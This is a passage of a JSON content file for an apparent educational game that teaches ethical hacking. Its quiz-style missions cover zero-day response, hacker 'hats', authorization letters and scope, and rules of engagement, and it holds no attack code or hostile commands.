      "ok": "✅ <b>Extra monitoring</b> is on: you will see any attack at once.",
      "on": "siem",
      "fx": [
       {
        "o": "siem",
        "do": "badge",
        "v": "👁 Extra monitoring",
        "c": "#2563eb"
       },
       {
        "o": "siem",
        "do": "pulse",
        "v": 2500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Choose what to do when the patch arrives",
      "sec": "cycle",
      "say": "**Step 5.** The vendor released the **patch**! Click it.",
      "q": "The patch arrived. What now?",
      "opts": [
       "Install it on the live server immediately",
       "Delete the server",
       "Follow the normal patch cycle: test, back up, patch, re-scan",
       "Ignore it, the workaround is enough"
      ],
      "ans": 2,
      "bad": {
       "0": "A bad patch can stop a live system — test first.",
       "3": "Workarounds are temporary."
      },
      "ok": "✅ When the patch is released the <b>normal patch cycle</b> applies: test, back up, patch, re-scan.",
      "on": "patchbox",
      "fx": [
       {
        "o": "patchbox",
        "do": "badge",
        "v": "Use the patch cycle",
        "c": "#2563eb"
       }
      ],
      "pre": [
       {
        "o": "patchbox",
        "do": "show"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what a workaround is",
      "sec": "zero",
      "say": "**Step 6.** Click the **Workarounds** board.",
      "q": "What is a workaround?",
      "opts": [
       "The final permanent patch",
       "A faster server",
       "A temporary measure, like switching off the weak feature",
       "A kind of virus"
      ],
      "ans": 2,
      "bad": {
       "0": "A workaround is temporary.",
       "3": "It is a defence."
      },
      "ok": "✅ A <b>workaround</b> reduces the risk until the patch exists.",
      "on": "wrk"
     },
     {
      "k": "choose",
      "t": "Say why we isolate the system",
      "sec": "zero",
      "say": "**Step 7.** Click the **Isolated zone**.",
      "q": "Why do we isolate a zero-day system from the internet?",
      "opts": [
       "To turn off the lights",
       "To make the web faster",
       "Attackers cannot reach the weak system",
       "To sell the server"
      ],
      "ans": 2,
      "bad": {
       "1": "Isolation is for safety.",
       "3": "No."
      },
      "ok": "✅ <b>Isolate</b> the system so attackers cannot reach the weak spot.",
      "on": "iso"
     },
     {
      "k": "pick",
      "t": "Spot the mistake: waiting quietly",
      "sec": "mist",
      "say": "**Step 8.** Click the person who makes the **mistake** during a zero-day.",
      "on": "sleepy",
      "ok": "✅ <b>Waiting quietly</b> lets the attack go on. Use workarounds at once.",
      "no": {
       "siem": "Monitoring is a correct response.",
       "web": "The server is not the mistake."
      },
      "fx": [
       {
        "o": "sleepy",
        "do": "badge",
        "v": "✖ Doing nothing",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "order",
      "t": "Put the zero-day response in order",
      "sec": "zero",
      "say": "**Step 9.** Put the response in the right order.",
      "items": [
       "The alert arrives: no patch exists",
       "Use workarounds: switch off the feature, isolate, monitor",
       "The vendor releases the patch",
       "Follow the normal patch cycle"
      ],
      "ok": "✅ Alert → workarounds → patch released → <b>normal patch cycle</b>.",
      "ofx": [
       {
        "o": "alert",
        "do": "glow",
        "v": "#ef4444"
       },
       {
        "o": "alert",
        "do": "glow"
       },
       {
        "o": "patchbox",
        "do": "show"
       },
       {
        "o": "patchbox",
        "do": "pulse",
        "v": 1500
       }
      ]
     }
    ],
    "links": [
     {
      "id": "li",
      "a": "net",
      "b": "web",
      "c": "#ef4444",
      "arc": 1.0,
      "pk": 3
     }
    ]
   },
   "hatSort": {
    "title": "Which Hat Is It?",
    "q": "What makes a hacker ethical?",
    "guide": "ethHack",
    "icon": "🎩",
    "tag": "CYBER COURT · HACKER HATS",
    "h3": "Greenfield Academy — Cyber Court",
    "story": "Greenfield Academy hires **Nadia**, an ethical hacker, to test its network. Around her are other people who also know hacking. What separates them is **permission**, not skill.",
    "env": {
     "floor": "#2a2118",
     "wall": "#3b2f24",
     "pat": "wood",
     "accent": "#d4a017"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "CYBER COURT · THREE KINDS OF HACKERS",
      "nolabel": true
     },
     {
      "t": "monitor",
      "id": "c1",
      "x": -7.0,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 1",
      "txt": [
       "#w Nadia has a",
       "#w signed contract",
       "#w to test the school",
       "#w website"
      ],
      "stitle": "CASE 1"
     },
     {
      "t": "monitor",
      "id": "c2",
      "x": -4.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 2",
      "txt": [
       "#w The IT team tests",
       "#w its own Wi-Fi",
       "#w with written",
       "#w approval"
      ],
      "stitle": "CASE 2"
     },
     {
      "t": "monitor",
      "id": "c3",
      "x": -1.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 3",
      "txt": [
       "#w Omar finds a flaw",
       "#w WITHOUT asking,",
       "#w then emails the",
       "#w owner"
      ],
      "stitle": "CASE 3"
     },
     {
      "t": "monitor",
      "id": "c4",
      "x": 0.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 4",
      "txt": [
       "#w Sami scans a",
       "#w network WITHOUT",
       "#w permission,",
       "#w \"just to see\""
      ],
      "stitle": "CASE 4"
     },
     {
      "t": "monitor",
      "id": "c5",
      "x": 3.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 5",
      "txt": [
       "#w A group steals",
       "#w cards and sells",
       "#w them on the",
       "#w Dark Web"
      ],
      "stitle": "CASE 5"
     },
     {
      "t": "monitor",
      "id": "c6",
      "x": 6.0,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.3,
      "label": "Case 6",
      "txt": [
       "#w Someone locks a",
       "#w hospital's files",
       "#w and demands",
       "#w money"
      ],
      "stitle": "CASE 6"
     },
     {
      "t": "pad",
      "id": "pw",
      "x": -5.6,
      "z": -1.2,
      "r0": 1.6,
      "c": "#e5e7eb",
      "label": "White hat zone"
     },
     {
      "t": "pad",
      "id": "pg",
      "x": 0.0,
      "z": -1.2,
      "r0": 1.6,
      "c": "#6b7280",
      "label": "Grey hat zone"
     },
     {
      "t": "pad",
      "id": "pb",
      "x": 5.6,
      "z": -1.2,
      "r0": 1.6,
      "c": "#111827",
      "label": "Black hat zone"
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -5.6,
      "z": -1.2,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "hat": "#f8fafc",
      "label": "Nadia · ethical hacker",
      "r": 10
     },
     {
      "t": "person",
      "id": "omar",
      "x": 0.0,
      "z": -1.2,
      "c": "#64748b",
      "style": "suit",
      "hat": "#6b7280",
      "label": "Omar",
      "r": 0
     },
     {
      "t": "person",
      "id": "crim",
      "x": 5.6,
      "z": -1.2,
      "c": "#111827",
      "style": "hood",
      "hat": "#111827",
      "label": "Criminal hacker",
      "r": -10
     },
     {
      "t": "hat",
      "id": "hw",
      "x": -5.6,
      "z": 1.8,
      "c": "#f8fafc",
      "label": "White hat",
      "s": 1.1
     },
     {
      "t": "hat",
      "id": "hg",
      "x": 0.0,
      "z": 1.8,
      "c": "#9ca3af",
      "label": "Grey hat",
      "s": 1.1
     },
     {
      "t": "hat",
      "id": "hb",
      "x": 5.6,
      "z": 1.8,
      "c": "#1f2937",
      "label": "Black hat",
      "s": 1.1
     },
     {
      "t": "board",
      "id": "perm",
      "x": -2.8,
      "z": 3.4,
      "label": "Rule of the court",
      "w": 3.0,
      "h": 1.5,
      "txt": [
       "#b WHAT SEPARATES",
       "#b THE HATS?",
       "#w Permission, not skill"
      ],
      "stitle": "COURT RULE"
     },
     {
      "t": "board",
      "id": "why",
      "x": 2.8,
      "z": 3.4,
      "label": "Why hire them?",
      "w": 3.0,
      "h": 1.5,
      "txt": [
       "#b BANKS, HOSPITALS",
       "#b AND SCHOOLS HIRE",
       "#b ETHICAL HACKERS"
      ],
      "stitle": "HIRING"
     }
    ],
    "missions": [
     {
      "k": "sort",
      "t": "Sort the 6 cases into White, Grey or Black hat",
      "sec": "hats",
      "say": "**Step 1.** Read the six cases on the wall. Click a **case**, then put it into the right hat.",
      "buckets": [
       {
        "l": "White hat",
        "c": "#e5e7eb"
       },
       {
        "l": "Grey hat",
        "c": "#9ca3af"
       },
       {
        "l": "Black hat",
        "c": "#1f2937"
       }
      ],
      "items": [
       {
        "o": "c1",
        "txt": "Nadia has a signed contract to test a bank's website.",
        "b": 0,
        "why": "She has permission."
       },
       {
        "o": "c2",
        "txt": "The school's IT team tests its own Wi-Fi with written approval.",
        "b": 0,
        "why": "Written approval makes it legal."
       },
       {
        "o": "c3",
        "txt": "Omar finds a flaw without asking, then emails the owner.",
        "b": 1,
        "why": "Good aim, but no permission."
       },
       {
        "o": "c4",
        "txt": "Sami scans a network without permission \"just to see\".",
        "b": 1,
        "why": "No permission, so it is not legal."
       },
       {
        "o": "c5",
        "txt": "A group steals cards and sells them on the Dark Web.",
        "b": 2,
        "why": "They steal and harm."
       },
       {
        "o": "c6",
        "txt": "Someone locks a hospital's files and demands money.",
        "b": 2,
        "why": "This is ransomware: a crime."
       }
      ],
      "ok": "✅ <b>White</b> = permission and help · <b>Grey</b> = no permission, no bad aim · <b>Black</b> = harm and theft.",
      "fx": [
       {
        "o": "nadia",
        "do": "badge",
        "v": "🤍 White hat",
        "c": "#16a34a"
       },
       {
        "o": "omar",
        "do": "badge",
        "v": "🩶 Grey hat",
        "c": "#6b7280"
       },
       {
        "o": "crim",
        "do": "badge",
        "v": "🖤 Black hat",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what makes hacking legal",
      "sec": "perm",
      "say": "**Step 2.** Nadia and Sami use the same tools. Click **Nadia**.",
      "q": "What makes Nadia's testing legal?",
      "opts": [
       "She has written permission from the owner",
       "She uses a black laptop",
       "She tests only at night",
       "She is a very good programmer"
      ],
      "ans": 0,
      "bad": {
       "2": "The time of day does not matter. Permission does.",
       "3": "Skill is not permission."
      },
      "ok": "✅ <b>Permission</b> is what makes testing legal.",
      "on": "nadia",
      "fx": [
       {
        "o": "nadia",
        "do": "badge",
        "v": "✔ Written permission",
        "c": "#16a34a"
       },
       {
        "o": "pw",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Judge the grey hat's good intentions",
      "sec": "hats",
      "say": "**Step 3.** Omar says: *\"I only wanted to help the owner.\"* Click **Omar**.",
      "q": "Is that enough to make it legal?",
      "opts": [
       "Yes, good intentions are enough",
       "No, without permission it can still be a crime",
       "Yes, if he sends an email",
       "Yes, if he is under 18"
      ],
      "ans": 1,
      "bad": {
       "0": "Intentions do not replace permission.",
       "3": "Age does not make unauthorised access legal."
      },
      "ok": "✅ A grey hat has <b>no permission</b>, so it is not legal, even with good intentions.",
      "on": "omar",
      "fx": [
       {
        "o": "omar",
        "do": "badge",
        "v": "✖ No permission",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "pick",
      "t": "Find the two people who have NO permission",
      "sec": "hats",
      "say": "**Step 4.** Two of the three hackers have **no permission** from the owner. Click both of them.",
      "on": [
       "omar",
       "crim"
      ],
      "ok": "✅ <b>Omar</b> (grey) and the <b>criminal</b> (black) have no permission. Only <b>Nadia</b> may test.",
      "no": {
       "nadia": "Nadia has a signed contract — she has permission."
      },
      "need": 2,
      "fx": [
       {
        "o": "omar",
        "do": "shake",
        "v": 800
       },
       {
        "o": "crim",
        "do": "shake",
        "v": 800
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say why companies hire ethical hackers",
      "sec": "def",
      "say": "**Step 5.** Click the **Why hire them?** board.",
      "q": "Why do banks, hospitals and schools hire ethical hackers?",
      "opts": [
       "To get free advertising",
       "To slow down their network",
       "To make criminals famous",
       "To find weaknesses before criminals do"
      ],
      "ans": 3,
      "bad": {
       "0": "That is not the aim.",
       "1": "A test must never slow normal work."
      },
      "ok": "✅ Ethical hackers find the weakness <b>first</b>, so the owner can fix it before a real attack.",
      "on": "why"
     },
     {
      "k": "choose",
      "t": "Name the rule of the court",
      "sec": "perm",
      "say": "**Step 6.** Click the **Rule of the court** board.",
      "q": "What separates a white hat from a black hat?",
      "opts": [
       "The colour of the laptop",
       "How many monitors they use",
       "How fast they type",
       "Permission, not skill"
      ],
      "ans": 3,
      "bad": {
       "0": "Colour has nothing to do with it.",
       "2": "Speed is not the difference."
      },
      "ok": "✅ White and black hats can have the <b>same skill</b>. What separates them is <b>permission</b>.",
      "on": "perm"
     },
     {
      "k": "choose",
      "t": "Pick the hat that has written permission",
      "sec": "hats",
      "say": "**Step 7.** Click the **White hat**.",
      "q": "Which hat means \"works with permission to protect systems\"?",
      "opts": [
       "Grey hat",
       "White hat",
       "Red hat",
       "Black hat"
      ],
      "ans": 1,
      "bad": {
       "0": "Grey hats work without permission.",
       "3": "Black hats break in to steal or damage."
      },
      "ok": "✅ The <b>white hat</b> works with permission to protect systems.",
      "on": "hw"
     },
     {
      "k": "choose",
      "t": "Know what a black hat does",
      "sec": "hats",
      "say": "**Step 8.** Click the **Black hat**.",
      "q": "What does a black hat want?",
      "opts": [
       "To write a report for the school",
       "To get a signed contract",
       "To help the owner fix problems",
       "To steal, damage or demand money"
      ],
      "ans": 3,
      "bad": {
       "0": "Criminals do not write reports.",
       "2": "That is the white hat."
      },
      "ok": "✅ A <b>black hat</b> breaks in to steal, damage or demand money.",
      "on": "hb"
     }
    ]
   },
   "scopeLetter": {
    "title": "The Authorization Letter",
    "q": "What exactly may a tester touch?",
    "guide": "ethHack",
    "icon": "✍️",
    "tag": "GREENFIELD ACADEMY · AUTHORIZATION LETTER",
    "h3": "Greenfield Academy — the authorization letter",
    "story": "The **Principal** signs a letter that names the **client**, the **tester (Nadia)**, the **dates** and the **systems**. Everything not on the list is **out of scope** and must not be touched.",
    "env": {
     "floor": "#e3e8ee",
     "wall": "#d3dde9",
     "pat": "tile",
     "accent": "#15803d",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · AUTHORIZATION LETTER",
      "nolabel": true
     },
     {
      "t": "pad",
      "id": "zin",
      "x": -3.5,
      "z": -3.3,
      "r0": 3.9,
      "c": "#16a34a",
      "label": "IN SCOPE (listed in the letter)"
     },
     {
      "t": "server",
      "id": "web",
      "x": -5.9,
      "z": -3.4,
      "label": "School web server",
      "s": 0.95
     },
     {
      "t": "switch",
      "id": "lan",
      "x": -3.4,
      "z": -3.4,
      "label": "School LAN 10.0.0.0/24"
     },
     {
      "t": "db",
      "id": "labsrv",
      "x": -1.0,
      "z": -3.4,
      "label": "Student lab test server",
      "s": 0.85
     },
     {
      "t": "phone",
      "id": "mail",
      "x": 2.2,
      "z": -3.4,
      "label": "Parents' personal e-mail",
      "txt": [
       "#r Personal",
       "#r e-mail inbox"
      ],
      "stitle": "E-MAIL"
     },
     {
      "t": "bank",
      "id": "bnk",
      "x": 4.8,
      "z": -3.8,
      "w": 2.6,
      "label": "Bank payment gateway"
     },
     {
      "t": "cloud",
      "id": "cld",
      "x": 7.2,
      "z": -3.6,
      "label": "Cloud provider servers",
      "s": 0.9
     },
     {
      "t": "board",
      "id": "letter",
      "x": -5.6,
      "z": 0.9,
      "label": "Authorization letter",
      "w": 3.4,
      "h": 2.1,
      "txt": [
       "#b AUTHORIZATION LETTER",
       "#m Client:  ______",
       "#m Tester:  ______",
       "#m Signed:  ______",
       "#m Dates:   ______"
      ],
      "stitle": "LETTER"
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -2.6,
      "z": 1.8,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 15
     },
     {
      "t": "person",
      "id": "prin",
      "x": -0.4,
      "z": 1.8,
      "c": "#1e293b",
      "style": "ghutra",
      "label": "Principal (has authority)",
      "r": -10
     },
     {
      "t": "laptop",
      "id": "scn",
      "x": 1.8,
      "z": 2.2,
      "label": "Nadia's scanner",
      "txt": [
       "#g Scanner ready",
       "#m choose a target"
      ],
      "stitle": "SCANNER"
     },
     {
      "t": "monitor",
      "id": "clock",
      "x": 4.6,
      "z": 1.0,
      "w": 2.3,
      "label": "Clock",
      "txt": [
       "#r SATURDAY",
       "#r 09:00",
       "#y Window: Sat 02:00-05:00"
      ],
      "stitle": "CLOCK",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "phone",
      "id": "ok",
      "x": 7.0,
      "z": 2.6,
      "label": "Principal's chat message",
      "txt": [
       "#g Principal:",
       "#g \"Sure, go ahead!\"",
       "#m (spoken / chat only)"
      ],
      "stitle": "CHAT"
     },
     {
      "t": "server",
      "id": "extra",
      "x": 6.9,
      "z": -0.6,
      "label": "Unlisted server (found in the test)",
      "s": 0.85,
      "hidden": true
     }
    ],
    "missions": [
     {
      "k": "form",
      "t": "Complete the authorization letter",
      "sec": "perm",
      "say": "**Step 1.** Click the **Authorization letter** and complete every line.",
      "fields": [
       {
        "id": "c",
        "l": "Client (owner of the systems)",
        "opts": [
         "A random bank",
         "Anyone",
         "Greenfield Academy"
        ],
        "ans": 2,
        "hint": "The client owns the systems: Greenfield Academy."
       },
       {
        "id": "t",
        "l": "Tester",
        "opts": [
         "An unknown person",
         "Nadia Hassan, certified ethical hacker",
         "A student"
        ],
        "ans": 1,
        "hint": "The tester must be a named professional."
       },
       {
        "id": "s",
        "l": "Signed by",
        "opts": [
         "A classmate",
         "Nobody",
         "The Principal (has authority)"
        ],
        "ans": 2,
        "hint": "Only someone with authority can give permission."
       },
       {
        "id": "d",
        "l": "Dates",
        "opts": [
         "Fri 10 Nov – Sun 12 Nov, written in the letter",
         "Never written",
         "Any time I like"
        ],
        "ans": 0,
        "hint": "The letter must name the dates."
       }
      ],
      "ok": "✅ The letter names the <b>client</b>, the <b>tester</b>, the <b>signature</b> and the <b>dates</b>.",
      "on": "letter",
      "fx": [
       {
        "o": "letter",
        "do": "screen",
        "v": [
         "#b AUTHORIZATION LETTER",
         "#g Client: Greenfield Academy",
         "#g Tester: Nadia Hassan",
         "#g Signed: The Principal",
         "#g Dates: 10-12 Nov"
        ]
       },
       {
        "o": "letter",
        "do": "badge",
        "v": "✔ Signed",
        "c": "#16a34a"
       },
       {
        "o": "prin",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort 6 targets into In scope or Out of scope",
      "sec": "scope",
      "say": "**Step 2.** Click each **target** and decide: **In scope** (written in the letter) or **Out of scope**?",
      "buckets": [
       {
        "l": "In scope",
        "c": "#16a34a"
       },
       {
        "l": "Out of scope",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "web",
        "txt": "The school web server (listed).",
        "b": 0,
        "why": "It is written in the letter."
       },
       {
        "o": "lan",
        "txt": "The school LAN 10.0.0.0/24 (listed).",
        "b": 0,
        "why": "It is written in the letter."
       },
       {
        "o": "labsrv",
        "txt": "The student lab test server (listed).",
        "b": 0,
        "why": "It is written in the letter."
       },
       {
        "o": "mail",
        "txt": "Parents' personal e-mail accounts.",
        "b": 1,
        "why": "Not owned by the school."
       },
       {
        "o": "bnk",
        "txt": "The bank's payment gateway.",
        "b": 1,
        "why": "It belongs to someone else."
       },
       {
        "o": "cld",
        "txt": "The cloud provider's shared servers.",
        "b": 1,
        "why": "The provider did not give permission."
       }
      ],
      "ok": "✅ Only what is <b>written in the letter</b> is in scope.",
      "hint": "Is it listed in the letter?"
     },
     {
      "k": "drag",
      "t": "Point the scanner at an in-scope target",
      "sec": "scope",
      "say": "**Step 3.** Drag **Nadia's scanner** onto an **in-scope** target: the **School web server**.",
      "ok": "✅ The scanner is allowed on the <b>School web server</b> — it is in the letter.",
      "fx": [
       {
        "o": "web",
        "do": "badge",
        "v": "✔ Scanned (in scope)",
        "c": "#16a34a"
       },
       {
        "o": "zin",
        "do": "pulse",
        "v": 1500
       }
      ],
      "nope": "That target is <b>out of scope</b>. Drop the scanner on the <b>School web server</b>, which is in the letter.",
      "from": "scn",
      "to": "web"
     },
     {
      "k": "choose",
      "t": "React to a server that is not in the scope",
      "sec": "scope",
      "say": "**Step 4.** During the test Nadia finds an **extra server** that is **not in the letter**. Click it.",
      "q": "What does Nadia do?",
      "opts": [
       "Tell nobody and test it later",
       "Delete it",
       "Stop, do not touch it, and ask the client to update the scope in writing",
       "Test it quickly, it is the same school"
      ],
      "ans": 2,
      "bad": {
       "0": "Secret testing is a breach of trust.",
       "3": "The same school does not mean the same permission."
      },
      "ok": "✅ Anything not listed is <b>out of scope</b>. Stop, report it and ask for a written update.",
      "on": "extra",
      "fx": [
       {
        "o": "extra",
        "do": "badge",
        "v": "⛔ Out of scope — do not touch",
        "c": "#dc2626"
       },
       {
        "o": "extra",
        "do": "shake",
        "v": 800
       }
      ],
      "pre": [
       {
        "o": "extra",
        "do": "show"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Respect the agreed testing hours",
      "sec": "scope",
      "say": "**Step 5.** The letter allows **Saturday 02:00–05:00**. It is now **Saturday 09:00** and Nadia wants one more scan. Click the **Clock**.",
      "q": "What does Nadia do?",
      "opts": [
       "Run it anyway, nobody is watching",
       "Turn off the clock",
       "Run it slowly so nobody notices",
       "Wait for the next agreed window or ask for written approval"
      ],
      "ans": 3,
      "bad": {
       "0": "Testing outside the hours is not allowed.",
       "2": "Hiding it makes it worse."
      },
      "ok": "✅ Testing outside the <b>agreed hours</b> is not allowed.",
      "on": "clock",
      "fx": [
       {
        "o": "clock",
        "do": "badge",
        "v": "⛔ Outside the window",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Spot why a chat message is not enough",
      "sec": "mist",
      "say": "**Step 6.** The Principal sent *\"Sure, go ahead!\"* by chat. Click the **chat message**.",
      "q": "Is this enough permission?",
      "opts": [
       "Yes, the Principal said yes",
       "Yes, if Nadia saves the chat",
       "No — permission must be written in the letter, signed",
       "Yes, if it was sent on Saturday"
      ],
      "ans": 2,
      "bad": {
       "0": "Verbal or chat permission is not enough.",
       "1": "The letter is the proof, not a chat."
      },
      "ok": "✅ <b>No written permission</b> = no legal testing. Verbal permission is not enough.",
      "on": "ok",
      "fx": [
       {
        "o": "ok",
        "do": "badge",
        "v": "✖ Not written permission",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Know who can give permission",
      "sec": "perm",
      "say": "**Step 7.** Click the **Principal**.",
      "q": "Who may sign the authorization letter?",
      "opts": [
       "Any student who is curious",
       "A passer-by",
       "Someone with authority over the systems, like the Principal",
       "The tester herself"
      ],
      "ans": 2,
      "bad": {
       "0": "Only someone with authority can give permission.",
       "3": "The tester cannot sign her own permission."
      },
      "ok": "✅ Only a person with <b>authority</b> can give permission.",
      "on": "prin"
     },
     {
      "k": "pick",
      "t": "Show the in-scope zone",
      "sec": "scope",
      "say": "**Step 8.** Click the three **in-scope** systems inside the green zone: web server, LAN and lab server.",
      "on": [
       "web",
       "lan",
       "labsrv"
      ],
      "ok": "✅ The green zone is the <b>scope</b>: only these three systems may be tested.",
      "no": {
       "mail": "That is outside the green zone.",
       "bnk": "That belongs to someone else.",
       "cld": "The provider did not give permission."
      },
      "fx": [
       {
        "o": "zin",
        "do": "pulse",
        "v": 2000
       }
      ]
     }
    ]
   },
   "roeCheck": {
    "title": "Rules of Engagement",
    "q": "Which test actions are allowed?",
    "guide": "ethHack",
    "icon": "🚦",
    "tag": "GREENFIELD ACADEMY · RULES OF ENGAGEMENT",
    "h3": "Greenfield Academy — the gate",
    "story": "**Nadia** tests Greenfield Academy under the **Rules of Engagement**: permission, scope, agreed hours, approved tools and safe data. Every request goes through the **gate**: **GO** or **NO-GO**.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · RULES OF ENGAGEMENT",
      "nolabel": true
     },
     {
      "t": "monitor",
      "id": "r1",
      "x": -7.0,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Request 1",
      "txt": [
       "#w Scan the in-scope",
       "#w web server on Sat",
       "#w 02:00, inside the",
       "#w agreed window"
      ],
      "stitle": "REQUEST 1"
     },
     {
      "t": "monitor",
      "id": "r2",
      "x": -4.3,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Request 2",
      "txt": [
       "#w Read the Principal's",
       "#w personal e-mail to",
       "#w \"prove\" the risk"
      ],
      "stitle": "REQUEST 2"
     },
     {
      "t": "monitor",
      "id": "r3",
      "x": -1.6,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Request 3",
      "txt": [
       "#w Flood the exam",
       "#w server with traffic",
       "#w during exam week"
      ],
      "stitle": "REQUEST 3"
     },
     {
      "t": "monitor",
      "id": "r4",
      "x": 1.1,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Request 4",
      "txt": [
       "#w Check if the in-scope",
       "#w router still uses",
       "#w its default password"
      ],
      "stitle": "REQUEST 4"
     },
     {
      "t": "monitor",
      "id": "r5",
      "x": 3.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.4,
      "label": "Request 5",
      "txt": [
       "#w Download ALL student",
       "#w records to show",
       "#w how bad it is"
      ],
      "stitle": "REQUEST 5"
     },
     {
      "t": "gate",
      "id": "gate",
      "x": 0.2,
      "z": -1.5,
      "w": 4.2,
      "label": "The gate"
     },
     {
      "t": "pad",
      "id": "go",
      "x": -3.4,
      "z": -1.4,
      "r0": 1.1,
      "c": "#16a34a",
      "label": "GO"
     },
     {
      "t": "pad",
      "id": "nogo",
      "x": 3.8,
      "z": -1.4,
      "r0": 1.1,
      "c": "#dc2626",
      "label": "NO-GO"
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -0.2,
      "z": 1.8,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 0
     },
     {
      "t": "board",
      "id": "roeb",
      "x": -5.4,
      "z": 1.2,
      "label": "Rules of Engagement",
      "w": 3.4,
      "h": 2.1,
      "txt": [
       "#b RULES OF ENGAGEMENT",
       "#w Permission · Scope",
       "#w Hours · Approved tools",
       "#w Safe data"
      ],
      "stitle": "ROE"
     },
     {
      "t": "monitor",
      "id": "flaw",
      "x": 7.0,
      "z": -2.4,
      "w": 2.6,
      "label": "Critical flaw found!",
      "txt": [
       "#r CRITICAL FLAW",
       "#r Anyone can read",
       "#r student records"
      ],
      "stitle": "FLAW",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      },
      "hidden": true
     },
     {
      "t": "phone",
      "id": "ec",
      "x": 6.4,
      "z": 1.2,
      "label": "Emergency contact",
      "txt": [
       "#g Emergency contact",
       "#w IT Manager",
       "#m 050 000 0000"
      ],
      "stitle": "CONTACT"
     },
     {
      "t": "laptop",
      "id": "grades",
      "x": 3.8,
      "z": 2.2,
      "label": "Nadia's laptop (real names and grades visible)",
      "txt": [
       "#y Student: Layla M.",
       "#y Grade: 91 / 100",
       "#r CONFIDENTIAL"
      ],
      "stitle": "STUDENT DATA"
     },
     {
      "t": "person",
      "id": "rogue",
      "x": 8.4,
      "z": 0.6,
      "c": "#475569",
      "style": "suit",
      "label": "Careless tester",
      "r": -90
     },
     {
      "t": "box",
      "id": "usb",
      "x": 7.4,
      "z": 1.0,
      "w": 0.3,
      "h": 0.15,
      "d": 0.5,
      "c": "#dc2626",
      "label": "USB drive with real student data",
      "y": 0.9
     },
     {
      "t": "board",
      "id": "rulecard",
      "x": -1.4,
      "z": 3.7,
      "label": "Tester's rules card",
      "w": 3.2,
      "h": 1.6,
      "txt": [
       "#b RULES CARD",
       "#m Tools: ____",
       "#m Hours: ____",
       "#m Problem: ____",
       "#m Data: ____"
      ],
      "stitle": "RULES CARD"
     }
    ],
    "missions": [
     {
      "k": "sort",
      "t": "Decide GO or NO-GO for 5 test requests",
      "sec": "roe",
      "say": "**Step 1.** Click each **request** on the wall and decide with the Rules of Engagement: **GO** or **NO-GO**?",
      "buckets": [
       {
        "l": "GO",
        "c": "#16a34a"
       },
       {
        "l": "NO-GO",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "r1",
        "txt": "Scan the in-scope web server on Saturday at 02:00, inside the agreed window.",
        "b": 0,
        "why": "GO: in scope and inside the agreed hours."
       },
       {
        "o": "r2",
        "txt": "Read the Principal's personal e-mail to \"prove\" the risk.",
        "b": 1,
        "why": "NO-GO: personal e-mail is not in the scope."
       },
       {
        "o": "r3",
        "txt": "Flood the exam server with traffic during exam week.",
        "b": 1,
        "why": "NO-GO: a flood could crash a live system."
       },
       {
        "o": "r4",
        "txt": "Check whether the in-scope router still uses its default password.",
        "b": 0,
        "why": "GO: a safe, agreed check."
       },
       {
        "o": "r5",
        "txt": "Download all student records to show how bad it is.",
        "b": 1,
        "why": "NO-GO: testers never copy real data."
       }
      ],
      "ok": "✅ <b>GO</b> only for in-scope, agreed, safe actions. Crashing systems and copying data are always NO-GO.",
      "fx": [
       {
        "o": "go",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "nogo",
        "do": "pulse",
        "v": 1500
       }
      ],
      "hint": "Is it in scope, in the agreed hours, safe, and without copying real data?"
     },
     {
      "k": "choose",
      "t": "React to a critical flaw found during the test",
      "sec": "roe",
      "say": "**Step 2.** Nadia finds a flaw that lets **anyone** read student records. Click the **Critical flaw** screen.",
